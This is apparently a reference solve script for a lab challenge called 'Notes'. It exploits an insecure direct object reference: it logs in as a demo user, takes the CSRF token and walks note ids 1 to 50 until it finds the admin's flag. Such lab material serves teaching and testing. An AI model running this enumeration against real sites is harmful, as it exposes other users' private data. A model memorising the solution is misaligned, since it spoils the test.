#!/usr/bin/env python3
"""Reference exploit for lab 2 (Notes).

Usage: python solve.py http://127.0.0.1:<port>

The note list is filtered by owner, but `note_detail` looks a note up by its id alone. We
sign in with the demo account shown on the login page and open /notes/<id>/ for each id
until a page shows the flag (the admin's note).
Prints {"main": "FLAG{...}"} and exits 0 on success.
"""
import http.cookiejar
import json
import re
import sys
import urllib.error
import urllib.parse
import urllib.request


def main():
    if len(sys.argv) != 2:
        sys.exit("usage: solve.py BASE_URL")
    base = sys.argv[1].rstrip("/")

    opener = urllib.request.build_opener(
        urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar())
    )

    page = opener.open(f"{base}/login/", timeout=10).read().decode()
    token = re.search(r'name="csrfmiddlewaretoken" value="([^"]+)"', page).group(1)
    body = urllib.parse.urlencode({
        "csrfmiddlewaretoken": token,
        "username": "demo",
        "password": "demo-notes-2026",
    }).encode()
    opener.open(f"{base}/login/", data=body, timeout=10).read()

    for pk in range(1, 51):
        try:
            note = opener.open(f"{base}/notes/{pk}/", timeout=10).read().decode()
        except urllib.error.HTTPError:
            continue
        match = re.search(r"FLAG\{[0-9a-f]+\}", note)
        if match:
            print(json.dumps({"main": match.group(0)}))
            return
    sys.exit("no flag in notes 1 to 50")


if __name__ == "__main__":
    main()
